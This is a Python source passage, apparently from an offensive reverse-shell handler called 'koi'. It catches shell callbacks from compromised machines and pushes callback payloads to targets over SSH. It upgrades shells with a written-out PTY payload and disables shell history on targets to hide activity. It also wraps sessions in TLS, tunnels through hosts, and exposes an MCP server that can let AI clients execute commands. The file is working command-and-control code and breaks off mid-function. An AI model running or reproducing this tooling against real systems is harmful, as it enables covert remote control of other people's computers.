from __future__ import annotations

import os
import re
import readline
import select
import shutil
import signal
import socket
import subprocess
import sys
import threading
import uuid
import time
from typing import Callable, Dict, Optional

from koi.utils.config import CONFIG
from koi.utils.constants import SOCKET_BUFFER_SIZE
import koi.utils.config as config_module
from koi.utils.cli import (
    check_usage,
    print_help,
    resolve_command,
    tokenize,
    resolve_os_type,
    set_session_provider,
    OS_ALIASES,
    SCREENABLE_SENTINEL,
    TOGGLE_SENTINEL,
)
from koi.utils.connect import TRANSPORTS, TransportError, get_transport
from koi.utils.powerupgrade import upgrade_windows_conptyshell
from koi.utils.tls import server_context, is_tls_client_hello, try_tls_handshake, encrypt_payload
from koi.utils.interact import interact
from koi.utils.tcp import get_local_ip
from koi.modules.loader import load_modules, get_module
from koi.session import Session, SessionBusy, recv_ready
from koi.tunnel.manager import TunnelManager
from koi.utils.ui import (
    colored_text, display_art, print_report_box,
    breaker_with_text, notify, Spinner, print_payloads,
    platform_badge,
    PUMPKIN, WHITE, SILVER, CORAL,
    bold, plain, muted, accent, alert,
    gradient_text, yesno,
)
from koi.utils.obfuscate_ui import run_obfuscate_ui
from koi.utils.config_ui import run_config_ui

LOCALUSER = os.getenv("USER") or os.getenv("USERNAME") or "user"

_IPV4_PAT = r'(?<!\d)(?:25[0-5]|2[0-4]\d|[01]?\d\d?)(?:\.(?:25[0-5]|2[0-4]\d|[01]?\d\d?)){3}(?!\d)'
_MAC_PAT  = r'(?<![0-9a-fA-F])(?:[0-9a-fA-F]{2}[:\-]){5}[0-9a-fA-F]{2}(?![0-9a-fA-F])'
_IPV6_PAT = (
    r'(?<![0-9a-fA-F:])'
    r'(?:'
    r'(?:[0-9a-fA-F]{1,4}:){7}[0-9a-fA-F]{1,4}'
    r'|(?:[0-9a-fA-F]{1,4}:){1,7}:'
    r'|(?:[0-9a-fA-F]{1,4}:){1,6}:[0-9a-fA-F]{1,4}'
    r'|(?:[0-9a-fA-F]{1,4}:){1,5}(?::[0-9a-fA-F]{1,4}){1,2}'
    r'|(?:[0-9a-fA-F]{1,4}:){1,4}(?::[0-9a-fA-F]{1,4}){1,3}'
    r'|(?:[0-9a-fA-F]{1,4}:){1,3}(?::[0-9a-fA-F]{1,4}){1,4}'
    r'|(?:[0-9a-fA-F]{1,4}:){1,2}(?::[0-9a-fA-F]{1,4}){1,5}'
    r'|[0-9a-fA-F]{1,4}:(?::[0-9a-fA-F]{1,4}){1,6}'
    r'|:(?::[0-9a-fA-F]{1,4}){1,7}'
    r')'
    r'(?![0-9a-fA-F:])'
)


def _pad_tag(tag, *, bytes_mode=False):
    label = tag.encode() if bytes_mode else tag
    bra, ket, sp = (b'<', b'>', b' ') if bytes_mode else ('<', '>', ' ')
    min_len = len(label) + 2
    def _replace(m):
        n = len(m.group())
        if n <= min_len:
            return bra + label + ket
        pad = n - min_len
        return bra + sp * (pad // 2) + label + sp * (pad - pad // 2) + ket
    return _replace


def _build_masks(specs):
    text, binary = [], []
    for pat, tag in specs:
        rx_t, rx_b = re.compile(pat), re.compile(pat.encode())
        text.append((rx_t, _pad_tag(tag)))
        binary.append((rx_b, _pad_tag(tag, bytes_mode=True)))
    return tuple(text), tuple(binary)


_MASKS_TEXT, _MASKS_BYTES = _build_masks([
    (_IPV4_PAT, "IP"),
    (_MAC_PAT,  "MAC"),
    (_IPV6_PAT, "IPv6"),
])
_PROMPT_ARROW = gradient_text(" ❯ ", PUMPKIN, CORAL)

_ACCEPT_TIMEOUT = 1.0
_SHORT_SLEEP = 0.15
_MEDIUM_SLEEP = 0.2
_LONG_SLEEP = 0.5
_INTERACT_IO_TIMEOUT = 3.0
_CONNECT_WAIT = 8.0
_CONNECT_POLL = 0.1
# Never contacted: get_local_ip only reads the routing table for the source IP.
_DEFAULT_ROUTE_PROBE = "1.1.1.1"

_RL_LIB_UNSET = object()
_rl_lib = _RL_LIB_UNSET


def _readline_lib():
    # Python's readline module can't swap the prompt readline caches mid-input(),
    # so reach into the live GNU libreadline for rl_set_prompt/rl_on_new_line.
    global _rl_lib
    if _rl_lib is not _RL_LIB_UNSET:
        return _rl_lib
    _rl_lib = None
    try:
        import ctypes
        import ctypes.util
        name = ctypes.util.find_library("readline")
        if name and "GNU readline" in (readline.__doc__ or ""):
            lib = ctypes.CDLL(name)
            lib.rl_set_prompt.argtypes = [ctypes.c_char_p]
            lib.rl_set_prompt.restype = ctypes.c_int
            lib.rl_on_new_line.restype = ctypes.c_int
            lib.rl_redisplay.restype = None
            _rl_lib = lib
    except Exception:
        _rl_lib = None
    return _rl_lib


class _Mask:
    def __init__(self, real, check, masks):
        self._real  = real
        self._check = check
        self._masks = masks

    def write(self, data):
        if self._check():
            for pat, repl in self._masks:
                data = pat.sub(repl, data)
        return self._real.write(data)

    def __getattr__(self, name):
        return getattr(self._real, name)


class _MaskStream(_Mask):
    def __init__(self, real, check):
        super().__init__(real, check, _MASKS_TEXT)
        self.buffer = _Mask(real.buffer, check, _MASKS_BYTES)


class Listener:
    def __init__(self, host: str = "0.0.0.0", port: int = 4010, local_mode: bool = False,
                 keep_history: bool = False, no_log: bool = False):
        self.host = host
        self.port = port
        self.local_mode = local_mode
        self.keep_history = keep_history
        self.no_log = no_log
        config_module.LOCAL_MODE = local_mode
        self._sessions: Dict[int, Session] = {}
        self._next_id = 1
        self._id_lock = threading.Lock()
        self._running = False
        self._server_sock: Optional[socket.socket] = None
        self._in_session = False
        self._pending_notifications: list = []
        self._notif_lock = threading.Lock()
        self._term_lock = threading.Lock()
        self._pending_conpty: dict = {}
        self._conpty_staging: dict = {}
        self._conpty_lock = threading.Lock()
        self._pending_encrypt: dict = {}
        self._ssl_ctx = None
        self.screenable_mode: bool = False
        self._winch_pending: bool = False
        self._stopped: bool = False
        self._accepting: bool = True
        self._loggers: dict = {}
        self.mcp_server = None
        self._tunnels = TunnelManager(self)
        self.started_at: Optional[float] = None

    def _mask_ip(self, ip: str, kind: str = "remote") -> str:
        if self.screenable_mode:
            return "<LOCAL IP>" if kind == "local" else "<REMOTE IP>"
        return ip

    def _toggle_screenable(self) -> None:
        self.screenable_mode = not self.screenable_mode
        state = plain("ON") if self.screenable_mode else muted("OFF")
        self._execute_hidden_command(lambda: notify('info', f"Screenable mode {state}"))

    def _add(self, conn, addr) -> Session:
        with self._id_lock:
            sid = self._next_id
            self._next_id += 1
            sess = Session(id=sid, conn=conn, addr=addr)
            self._sessions[sid] = sess
        return sess

    def _snapshot(self) -> list[Session]:
        # Every reader goes through here: iterating the live dict raises if the accept thread inserts mid-walk.
        with self._id_lock:
            return list(self._sessions.values())

    def _resolve_session(self, ref: str) -> Optional[Session]:
        try:
            return self._sessions.get(int(ref))
        except ValueError:
            return next((s for s in self._snapshot() if s.tag == ref), None)

    def _require_alive_session(self, ref: str) -> Optional[Session]:
        self._prune()
        sess = self._resolve_session(ref)
        if sess is None:
            notify('error', f"Session {accent(ref)} not found.")
            return None
        if not sess.alive:
            notify('error', f"Session {accent(f'#{sess.id}')} is no longer alive.")
            self._remove(sess.id)
            return None
        return sess

    def _session_refs(self) -> list[str]:
        refs = []
        for s in self._snapshot():
            if s.alive:
                refs.append(s.tag if s.tag else str(s.id))
        return refs

    def _remove(self, sid: int) -> None:
        self._tunnels.stop(sid, quiet=True)
        with self._id_lock:
            sess = self._sessions.pop(sid, None)
        if sess:
            sess.close()
        if sid in self._loggers:
            self._loggers[sid].log_event("terminated")
            self._loggers[sid].close()
            del self._loggers[sid]

    def _prune(self, at_prompt: bool = False) -> None:
        for sess in self._snapshot():
            sess.probe()

        for sess in [s for s in self._snapshot() if not s.alive]:
            sid = sess.id
            label = sess.tag or self._mask_ip(sess.addr[0])
            uptime = sess._uptime()
            self._remove(sid)
            self._announce(
                'error',
                f"Session {bold(plain(f'#{sid}'))} lost {muted(f'({label}, up {uptime})')}",
                at_prompt=at_prompt,
            )

    def _accept_loop(self):
        while self._running:
            try:
                self._server_sock.settimeout(_ACCEPT_TIMEOUT)
                conn, addr = self._server_sock.accept()
            except socket.timeout:
                continue
            except OSError as exc:
                if not self._running:
                    break
                self._announce('error', f"Accept loop error, retrying: {exc}")
                time.sleep(0.5)
                continue

            # Purge expired encrypt tokens.
            now_mono = time.monotonic()
            self._pending_encrypt = {
                k: v for k, v in self._pending_encrypt.items()
                if now_mono < v["deadline"]
            }

            # Peek to detect TLS ClientHello before any other routing.
            tls_handled = False
            if self._pending_encrypt and self._ssl_ctx is not None:
                try:
                    head = conn.recv(3, socket.MSG_PEEK)
                except OSError:
                    head = b""
                if is_tls_client_hello(head):
                    tls_conn = try_tls_handshake(conn, self._ssl_ctx)
                    if tls_conn is not None:
                        self._handle_encrypt_callback(tls_conn, addr)
                        tls_handled = True
                    else:
                        conn.close()
                        tls_handled = True
            if tls_handled:
                continue

            pending = self._pending_conpty.get(addr[0])
            if pending is not None and time.monotonic() > pending[1]:
                self._pending_conpty.pop(addr[0], None)
                pending = None

            if not self._accepting and pending is None:
                conn.close()
                continue

            if pending is not None:
                self._pending_conpty.pop(addr[0], None)
                os_type = pending[0]
                staging = Session(id=-1, conn=conn, addr=addr)
                staging.os_type = os_type
                with self._conpty_lock:
                    self._conpty_staging[addr[0]] = staging
                continue

            sess = self._add(conn, addr)

            threading.Thread(
                target=self._detect_and_notify,
                args=(sess,),
                daemon=True,
                name=f"detect-{sess.id}",
            ).start()

    def _detect_and_notify(self, sess: Session) -> None:
        from koi.utils.detect import detect_os
        detect_os(sess)

        if not sess.alive:
            return

        os_tag = f" {muted('[')}{sess.os_label()}{muted(']')}" if sess.os_type else ""
        masked_ip = self._mask_ip(sess.addr[0])
        msg = f"{bold(plain(f'#{sess.id}'))}  {plain(masked_ip)}{muted(f':{sess.addr[1]}')}{os_tag}"
        self._announce('new', msg)

    def _queue_notification(self, msg_type: str, text: str) -> None:
        with self._notif_lock:
            self._pending_notifications.append((msg_type, text))

    def _announce(self, msg_type: str, text: str, at_prompt: bool = True) -> None:
        # The notice takes the current line and its newline frees the one below;
        # we redraw the prompt there with the *fresh* session count. rl_set_prompt
        # makes readline adopt that prompt so a later keypress doesn't repaint the
        # stale one; rl_on_new_line resyncs its cursor after the notice scrolled up.
        if self._in_session:
            self._queue_notification(msg_type, text)
            return

        if not at_prompt:
            notify(msg_type, text)
            return

        with self._term_lock:
            prompt = self._prompt()
            sys.stdout.write("\r\033[K")
            notify(msg_type, text)
            sys.stdout.flush()
            lib = _readline_lib()
            if lib is not None:
                lib.rl_set_prompt(prompt.encode())
                lib.rl_on_new_line()
                lib.rl_redisplay()
            else:
                visible = prompt.replace("\001", "").replace("\002", "")
                sys.stdout.write(visible + readline.get_line_buffer())
                sys.stdout.flush()

    def start(self):
        self._server_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self._server_sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self._server_sock.bind((self.host, self.port))
        self._server_sock.listen(16)
        self._running = True
        self.started_at = time.time()

        set_session_provider(self._session_refs)
        sys.stdout = _MaskStream(sys.stdout, lambda: self.screenable_mode)
        sys.stderr = _MaskStream(sys.stderr, lambda: self.screenable_mode)

        threading.Thread(target=self._accept_loop, daemon=True, name="accept").start()

        if CONFIG["display_art"]:
            display_art()
        notify('info', f"Listening on {bold(self.host)}:{bold(self.port)}")
        if self.local_mode:
            notify('warning', "Local mode enabled: using cache only, no external network calls")
        if self.no_log:
            notify('warning', "Logging disabled: sessions will not be recorded, koireview will show nothing new")
        if self.keep_history:
            notify('warning', "Target history preserved: upgraded shells will write to the target's history file")
        if self.mcp_server is not None:
            self.mcp_server.start()
            notify('info', f"MCP server on {bold(self.mcp_server.url)}")
            notify('status', muted(f"token: {self.mcp_server.token}"))
            if not self.mcp_server.allow_exec:
                notify('status', muted("MCP is read-only; use --mcp-allow-exec to permit exec and modules"))
        self._warn_log_accumulation()
        print()

        try:
            self._main_loop()
        finally:
            self.stop()

    def stop(self):
        if self._stopped:
            return
        self._stopped = True
        self._tunnels.shutdown_all()
        self._running = False
        if self._server_sock:
            try:
                self._server_sock.close()
            except OSError:
                pass
        with Spinner("Closing sessions..."):
            sessions = self._snapshot()
            for s in sessions:
                if s.upgraded:
                    s.send(b"exit\n")
            if any(s.upgraded for s in sessions):
                time.sleep(_LONG_SLEEP)
            for s in sessions:
                s.close()

    def _prompt(self) -> str:
        alive = sum(1 for s in self._snapshot() if s.alive)
        noun = "session" if alive == 1 else "sessions"
        count = colored_text(str(alive), PUMPKIN if alive else SILVER)
        anon_tag = colored_text(" [ANON]", PUMPKIN) if self.screenable_mode else ""
        pause_tag = colored_text(" [PAUSED]", CORAL) if not self._accepting else ""
        raw = (
            f"{LOCALUSER}"
            + colored_text("@", PUMPKIN)
            + colored_text("koi", WHITE)
            + anon_tag
            + pause_tag
            + muted("(")
            + count
            + muted(f" {noun})")
            + _PROMPT_ARROW
        )
        return re.sub(r'\033\[[^m]*m', lambda m: f'\001{m.group()}\002', raw)

    def _main_loop(self):
        _ctrlc = 0
        while self._running:
            try:
                raw = input(self._prompt()).strip()
                self._flush_pending_notifications()
                _ctrlc = 0
            except EOFError:
                break
            except KeyboardInterrupt:
                had_text = bool(readline.get_line_buffer().strip())
                print()
                self._flush_pending_notifications()
                if had_text:
                    _ctrlc = 0
                else:
                    _ctrlc += 1
                    if _ctrlc >= 3:
                        notify('info', f"Use {bold('exit')} to quit cleanly.")
                        _ctrlc = 0
                continue

            if not raw:
                continue

            if raw in (SCREENABLE_SENTINEL, TOGGLE_SENTINEL):
                self._scrub_last_history()
                if raw == SCREENABLE_SENTINEL:
                    self._toggle_screenable()
                else:
                    self._toggle_accepting()
                continue

            parts = tokenize(raw)
            cmd = resolve_command(parts[0])

            usage_err = check_usage(cmd, parts)
            if usage_err:
                notify('error', usage_err)
                continue

            try:
                keep_running = self._dispatch_command(cmd, parts)
            except KeyboardInterrupt:
                print()
                notify('warning', "Command interrupted.")
                continue
            except Exception as exc:
                notify('error', f"Command failed: {type(exc).__name__}: {exc}")
                continue
            if not keep_running:
                return

    def _dispatch_run(self, parts: list) -> None:
        if len(parts) < 3:
            if len(parts) == 2:
                mod_cls = get_module(parts[1])
                if mod_cls and mod_cls.usage:
                    notify('error', f"Usage: run {accent(mod_cls.usage)}")
                elif mod_cls:
                    notify('error', f"Usage: run {accent(mod_cls.name)} {accent('<id>')}")
                else:
                    notify('error', f"Unknown module {accent(parts[1])}, type {bold('modules')}")
            else:
                notify('error', f"Usage: run {accent('<module>')} {accent('<id>')} {accent('[args...]')}")
            return

        mod_name = parts[1]
        self._cmd_run(mod_name, parts[2], parts[3:])

    def _cmd_tunnel(self, argv: list[str]) -> None:
        usage = (f"Usage: tunnel {accent('<start|status|stop>')} {accent('<id>')} "
                 f"{muted('[cidr ...]  (routes, start only)')}")
        if not argv or argv[0] not in ("start", "status", "stop"):
            notify('error', usage)
            return
        sub = argv[0]
        if len(argv) < 2:
            notify('error', f"A session id is required.  {usage}")
            return
        sess = self._resolve_session(argv[1])
        if sess is None:
            notify('error', f"Session {accent(argv[1])} not found.")
            return
        if sub == "start":
            self._tunnels.start(sess, argv[2:])
        elif sub == "status":
            self._tunnels.status(sess)
        else:
            self._tunnels.stop(sess.id)

    def _cmd_connect(self, argv: list[str]) -> None:
        transport = get_transport(argv[0])
        if transport is None:
            supported = ", ".join(bold(name) for name in TRANSPORTS)
            notify('error', f"Unknown transport {accent(argv[0])}, supported: {supported}.")
            notify('status', muted(f"Example: connect ssh user@10.10.10.5  or  connect ssh user:pass@10.10.10.5"))
            return

        target = transport.parse(argv[1:])
        if target is None:
            notify('error', transport.usage)
            return

        host = transport.resolve_host(target)
        if host is None:
            notify('warning', f"{accent(target.destination)} is reached through a jump host.")
            notify('status', muted(
                "The callback IP comes from the default route; it has to be "
                "reachable from the target itself."
            ))
            target_ip = _DEFAULT_ROUTE_PROBE
        else:
            try:
                target_ip = socket.gethostbyname(host)
            except OSError:
                notify('error', f"Cannot resolve {accent(host)}.")
                return

        try:
            local_ip = get_local_ip(target_ip)
        except OSError:
            notify('error', f"No route to {accent(self._mask_ip(target_ip))}.")
            return

        if not self._accepting:
            notify('warning', f"Listener is {bold('paused')}, the callback would be refused.")
            notify('status', muted(f"Run {bold('start')} first."))
            return

        if not transport.resolve_auth(target):
            return

        notify('info', f"Callback to {bold(self._mask_ip(local_ip, 'local'))}{muted(':')}{bold(self.port)}")
        if self.host not in ("0.0.0.0", "::", local_ip):
            notify('warning', f"Listener is bound to {bold(self._mask_ip(self.host, 'local'))}, the callback goes elsewhere.")
            notify('status', muted(f"Nothing accepts it: rebind with {bold('--host 0.0.0.0')}, or the payload is lost."))
        if self.screenable_mode and not transport.direct:
            notify('warning', f"{transport.name} writes straight to the terminal, its output is not masked.")

        known = {s.id for s in self._snapshot()}
        script = transport.remote_script(local_ip, self.port)

        try:
            returncode = transport.execute(target, script)
        except FileNotFoundError as exc:
            binary = getattr(exc, 'filename', None) or transport.name
            notify('error', f"{accent(binary)} is not installed on this machine.")
            return
        except TransportError as exc:
            notify('error', str(exc))
            return
        except KeyboardInterrupt:
            print()
            notify('warning', "Connection cancelled.")
            return

        if returncode != 0:
            reason = transport.explain_exit(target, returncode)
            notify('error', f"{transport.name} failed ({reason}), payload not delivered.")
            return

        expect_ip = None if (host is None or transport.direct) else target_ip
        landed = self._wait_for_callback(known, expect_ip)
        if landed and transport.direct:
            landed.addr = (target_ip, landed.addr[1])
        if not landed:
            notify('warning', f"No callback after {int(_CONNECT_WAIT)}s.")
            notify('status', muted(
                "The payload ran but nothing came back: egress from the target is likely "
                "filtered, it has neither python nor bash, or it called back from another address."
            ))

    def _wait_for_callback(self, known: set[int], peer_ip: Optional[str]) -> Optional[Session]:
        # A NAT-ed target calls back from another address, so any new session is taken once the strict wait elapses.
        fallback: Optional[Session] = None
        with Spinner("Waiting for callback..."):
            deadline = time.monotonic() + _CONNECT_WAIT
            while time.monotonic() < deadline:
                for sess in self._snapshot():
                    if sess.id in known:
                        continue
                    if peer_ip is None or sess.addr[0] == peer_ip:
                        return sess
                    fallback = sess
                time.sleep(_CONNECT_POLL)
        if fallback is not None:
            notify('warning',
                   f"Callback came from {self._mask_ip(fallback.addr[0])}, not the "
                   f"target address — assuming it is the delivered shell.")
        return fallback

    @staticmethod
    def _scrub_last_history() -> None:
        try:
            readline.remove_history_item(readline.get_current_history_length() - 1)
        except Exception:
            pass

    def _cmd_self(self) -> None:
        from koi.utils.payloads import linux_callback_script
        script = linux_callback_script('127.0.0.1', self.port)
        subprocess.Popen(
            ['sh', '-c', script],
            stdin=subprocess.DEVNULL,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )

    def _cmd_stop_accepting(self) -> None:
        if not self._accepting:
            notify('warning', "Listener is already paused.")
            return
        self._accepting = False
        notify('warning', f"Listener {bold('paused')}, new connections refused.")

    def _cmd_start_accepting(self) -> None:
        if self._accepting:
            notify('info', "Listener is already accepting connections.")
            return
        self._accepting = True
        notify('success', f"Listener {bold('resumed')}, accepting new connections.")

    def _ensure_logger(self, sess: "Session"):
        if sess.id not in self._loggers:
            if self.no_log:
                from koi.utils.logger import NullLogger
                self._loggers[sess.id] = NullLogger()
            else:
                from koi.utils.logger import start_logger
                lg = start_logger(sess)
                self._loggers[sess.id] = lg
                sess.log_path = str(lg.path)
                notify('info', f"Logging to {muted(lg.path.name)}")
        return self._loggers[sess.id]

    def _execute_hidden_command(self, callback: Callable[[], None]) -> None:
        sys.stdout.write("\033[F\033[2K")
        callback()
        sys.stdout.flush()

    def _toggle_accepting(self) -> None:
        if self._accepting:
            self._execute_hidden_command(self._cmd_stop_accepting)
        else:
            self._execute_hidden_command(self._cmd_start_accepting)

    def _dispatch_command(self, cmd: str, parts: list[str]) -> bool:
        """False exits the main loop."""
        if cmd in ("exit", "quit"):
            self.stop()
            return False

        if cmd == "run":
            self._dispatch_run(parts)
            return True

        if cmd == "connect":
            self._cmd_connect(parts[1:])
            return True

        if cmd == "self":
            self._cmd_self()
            return True

        if cmd == "tunnel":
            self._cmd_tunnel(parts[1:])
            return True

        handlers = {
            "help":       (print_help, 2),
            "stop":       (self._cmd_stop_accepting, 0),
            "start":      (self._cmd_start_accepting, 0),
            "ls":         (self._cmd_ls, 0),
            "logs":       (self._cmd_logs, 0),
            "modules":    (self._cmd_modules, 0),
            "reload":     (self._cmd_reload, 0),
            "import":     (self._cmd_import, 1),
            "unimport":   (self._cmd_unimport, 1),
            "go":         (self._cmd_go, 1),
            "upgrade":    (self._cmd_upgrade, 1),
            "encrypt":    (self._cmd_encrypt, 1),
            "kill":       (self._cmd_kill, 1),
            "payload":    (self._cmd_payload, 1),
            "obfuscator": (self._cmd_obfuscate, 1),
            "settings":   (self._cmd_config, 0),
            "tag":        (self._cmd_tag, 2),
            "setshell":   (self._cmd_setshell, 2),
            "ifconfig":   (self._cmd_ifconfig, 0),
            "ipconfig":   (self._cmd_ifconfig, 0),
        }

        entry = handlers.get(cmd)
        if entry is None:
            notify('error', f"Unknown command: {accent(cmd)}, type {bold('help')}")
            return True

        handler, takes = entry
        args = parts[1:1 + takes]
        handler(*args, *[None] * (takes - len(args)))
        return True

    def _cmd_ls(self) -> None:
        self._prune()
        sessions = self._snapshot()
        if not sessions:
            notify('status', muted('No active sessions.'))
            return
        data = {}
        for s in sorted(sessions, key=lambda x: x.id):
            masked_ip = self._mask_ip(s.addr[0])
            tag_part = f" {muted('[')}{accent(s.tag)}{muted(']')}" if s.tag else ""
            tls_badge = f"  {accent('TLS')}" if s.encrypted else ""
            key = f"#{s.id}{tag_part}  {s.status_dot()}  {plain(masked_ip)}{muted(f':{s.addr[1]}')}{tls_badge}"
            data[key] = f"[{s.os_label()}]  {s._uptime()}"
        print_report_box("Sessions", data)

    def _warn_log_accumulation(self, threshold: int = 30) -> None:
        from koi.utils.logger import list_logs
        logs = list_logs()
        if len(logs) > threshold:
            notify('warning',
                f"{accent(str(len(logs)))} logs stored, "
                f"use {alert('koireview')} to check them out or {alert('koireview --clear')} to clear them."
            )

    def _cmd_logs(self) -> None:
        from koi.utils.logger import print_log_list
        print_log_list()

    def _cmd_reload(self) -> None:
        with Spinner("Reloading modules..."):
            modules = load_modules(reload=True)
        notify('info', f"Loaded {accent(str(len(modules)))} modules.")

    def _cmd_import(self, path: Optional[str]) -> None:
        if path is None:
            notify('status', f"Usage: import {accent('<path>')}")
            return
        from koi.modules.loader import import_module
        ok, msg = import_module(path)
        if ok:
            notify('success', f"Module {accent(msg)} imported.")
        else:
            notify('error', msg)

    def _cmd_unimport(self, name: Optional[str]) -> None:
        if name is None:
            notify('status', f"Usage: unimport {accent('<name>')}")
            return
        from koi.modules.loader import unimport_module
        ok, msg = unimport_module(name)
        if ok:
            notify('success', f"Module {accent(msg)} removed.")
        else:
            notify('error', msg)

    def _cmd_upgrade(self, ref: str) -> None:
        sess = self._require_alive_session(ref)
        if sess is None:
            return
        sid = sess.id
        if sess.upgraded:
            notify('warning', f"Session {accent(f'#{sid}')} is already upgraded.")
            if not yesno("Do you want to try upgrading again?"):
                return

        if sess.os_type in ("windows_cmd", "windows_ps"):
            if sess.encrypted:
                notify('warning', f"Upgrading a Windows session replaces the connection. TLS encryption will be lost.")
                if not yesno("Proceed anyway?"):
                    return
            upgrade_windows_conptyshell(
                sess, self._sessions, self.port,
                self._pending_conpty, self._conpty_staging, self._conpty_lock,
                self._mask_ip, logger=self._ensure_logger(sess),
            )
            return

        logger = self._ensure_logger(sess)
        sess.attach_logger(logger)

        with Spinner("Upgrading shell..."), sess.io(holder="upgrade"):
            pty_payload = (
                'if command -v script >/dev/null 2>&1; then '
                    'exec script -qc /bin/bash /dev/null 2>/dev/null || exec script -q /dev/null /bin/bash 2>/dev/null; '
                'else '
                    'exec /bin/bash -i 2>/dev/null || exec /bin/sh -i 2>/dev/null; '
                'fi\n'
            )

            logger.log_event("upgrade_start")
            self._drain(sess, 0.3)
            sess.send(pty_payload.encode())
            self._drain(sess, 0.8)

            if not sess.alive:
                notify('error', f"Session {accent(f'#{sid}')} died during upgrade.")
                return

            token = uuid.uuid4().hex[:8]
            sess.send(f"echo {token}\n".encode())
            response = self._drain_capture(sess, 1.5)

            if not sess.alive:
                notify('error', f"Session {accent(f'#{sid}')} died during upgrade.")
                return

            if token not in response:
                notify('error', f"Upgrade failed for session {accent(f'#{sid}')} (no PTY response).")
                logger.log_event("upgrade_failed")
                return

            if self.keep_history:
                sess.send(b"export TERM=xterm-256color\n")
            else:
                sess.send(b"export TERM=xterm-256color HISTSIZE=0 HISTFILESIZE=0\n")
            self._drain(sess, 0.3)

            self._sync_winsize(sess)
            self._drain(sess, 0.3)

            sess.upgraded = True
            logger.log_event("upgrade_done")

        notify('success', f"Shell {accent(f'#{sid}')} upgraded successfully.")

    # ----------------------------------------------------------- encrypt (TLS)

    _ENCRYPT_TIMEOUT = 30.0

    def _handle_encrypt_callback(self, tls_conn, addr) -> None:
        try:
            tls_conn.settimeout(5.0)
            line = b""
            while not line.endswith(b"\n") and len(line) < 256:
                chunk = tls_conn.recv(1)
                if not chunk:
                    tls_conn.close()
                    return
                line += chunk
            token = line.strip().decode(errors="replace")
        except (OSError, UnicodeDecodeError):
            tls_conn.close()
            return

        entry = self._pending_encrypt.pop(token, None)
        if entry is None:
            tls_conn.close()
            return

        tls_conn.settimeout(None)
        entry["tls_conn"] = tls_conn
        entry["tls_addr"] = addr

    def _cmd_encrypt(self, ref: str) -> None:
        sess = self._require_alive_session(ref)
        if sess is None:
            return
        sid = sess.id
        if sess.encrypted:
            notify('warning', f"Session {accent(f'#{sid}')} is already encrypted.")
            if not yesno("Do you want to try encrypting again?"):
                return

        if sess.os_type in ("windows_cmd", "windows_ps") and sess.upgraded:
            notify('error', f"Cannot encrypt an upgraded Windows session (ConPtyShell uses its own connection).")
            return

        if self._ssl_ctx is None:
            with Spinner("Generating TLS certificate..."):
                try:
                    self._ssl_ctx = server_context()
                except Exception as exc:
                    notify('error', f"Could not initialize TLS: {exc}")
                    return

        token = uuid.uuid4().hex
        local_ip = get_local_ip(sess.addr[0])
        payload = encrypt_payload(sess.os_type, local_ip, self.port, token)
        if payload is None:
            notify('error', f"No TLS payload for this session type.")
            return

        entry = {
            "session": sess,
            "deadline": time.monotonic() + self._ENCRYPT_TIMEOUT,
        }
        self._pending_encrypt[token] = entry

        with sess.io(holder="encrypt"):
            sess.send(payload.encode())
            notify('info', f"TLS payload sent to {accent(f'#{sid}')}, waiting for callback...")

            deadline = time.monotonic() + self._ENCRYPT_TIMEOUT
            while time.monotonic() < deadline:
                tls_conn = entry.get("tls_conn")
                if tls_conn is not None:
                    try:
                        sess.conn.close()
                    except OSError:
                        pass
                    sess.conn = tls_conn
                    sess.addr = entry["tls_addr"]
                    sess.encrypted = True
                    self._pending_encrypt.pop(token, None)
                    notify('success', f"Session {accent(f'#{sid}')} encrypted (TLS)")
                    return
                time.sleep(0.3)

        self._pending_encrypt.pop(token, None)
        notify('error', f"TLS callback from {accent(f'#{sid}')} timed out.")

    def _cmd_kill(self, ref: str) -> None:
        sess = self._resolve_session(ref)
        if sess is None:
            notify('error', f"Session {accent(ref)} not found.")
            return
        sid = sess.id
        with Spinner(f"Terminating session #{sid}..."):
            if sess.upgraded:
                sess.send(b"exit\n")
                time.sleep(_LONG_SLEEP)
            self._remove(sid)
        notify('success', f"Session {accent(f'#{sid}')} terminated.")

    def _cmd_go(self, ref: str) -> None:
        sess = self._require_alive_session(ref)
        if sess is None:
            return
        sid = sess.id

        ip, port = sess.addr
        is_windows_pty = sess.os_type in ("windows_cmd", "windows_ps") and sess.upgraded

        print()
        notify('info', f"Entering session {bold(alert(f'#{sid}'))} {plain(self._mask_ip(ip))}{muted(f':{port}')}")
        if sess.os_type in ("windows_cmd", "windows_ps") and not sess.upgraded:
            notify('status', muted('Ctrl+Z to background  ·  Ctrl+C interrupts remote  ·  line-by-line mode'))
        else:
            notify('status', muted('Ctrl+Z to background  ·  Ctrl+C sends SIGINT to remote'))
        print()

        if sess.upgraded:
            if not is_windows_pty:
                self._sync_winsize(sess)
                self._drain(sess, 0.3)
                sess.send(b"\n")
                time.sleep(_SHORT_SLEEP)
            self._winch_pending = False
            signal.signal(signal.SIGWINCH, lambda *_: setattr(self, "_winch_pending", True))

        if sess.os_type in ("windows_cmd", "windows_ps") and not sess.upgraded:
            sess.send(b"\r\n")
            time.sleep(_MEDIUM_SLEEP)
        elif not sess.upgraded:
            sess.send(b"\n")
            time.sleep(_SHORT_SLEEP)

        breaker_with_text()

        if is_windows_pty:
            sys.stdout.write("\033[2J\033[H")
            sys.stdout.flush()

        self._in_session = True
        logger = self._ensure_logger(sess)
        sess.attach_logger(logger)
        logger.log_event(f"enter {self._mask_ip(ip)}:{port}")
        try:
            reason = interact(
                sess,
                logger=logger,
                poll_resize=lambda: self._poll_winch(sess),
                io_timeout=_INTERACT_IO_TIMEOUT,
            )
        except SessionBusy:
            notify('error', f"Session {accent(f'#{sid}')} is busy ({sess.io_holder}); try again shortly.")
            return
        finally:
            self._in_session = False
            signal.signal(signal.SIGWINCH, signal.SIG_DFL)
        logger.log_event(reason)

        print()
        breaker_with_text()

        if reason == "backgrounded":
            print()
            notify('warning', f"Session {bold(plain(f'#{sid}'))} backgrounded. Back at listener shell.")
        elif reason == "disconnected":
            print()
            notify('error', f"Session {bold(plain(f'#{sid}'))} disconnected.")
            self._remove(sid)

        self._flush_pending_notifications()

    def _cmd_modules(self) -> None:
        modules = load_modules()
        if not modules:
            notify('status', muted("No modules found in src/koi/modules/."))
            return

        has_categories = any(cls.category for cls in modules.values())

        if has_categories:
            grouped = {}
            for name, cls in modules.items():
                cat = cls.category or "Other"
